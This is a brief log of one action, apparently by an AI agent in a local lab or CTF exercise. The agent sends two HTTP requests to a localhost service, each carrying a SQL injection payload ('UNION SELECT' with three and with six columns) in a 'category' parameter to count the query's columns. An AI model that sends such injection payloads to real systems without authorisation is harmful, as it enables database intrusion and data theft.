# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_union3","params":{"query":{"category":"Tech' UNION SELECT 1,2,3-- -"},"timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"测试 3 列 UNION","tool_name":"do_http_request"},{"identifier":"sqli_union6","params":{"query":{"category":"Tech' UNION SELECT 1,2,3,4,5,6-- -"},"timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"测试 6 列 UNION","tool_name":"do_http_request"}],"identifier":"sqli_colcount2"}
```

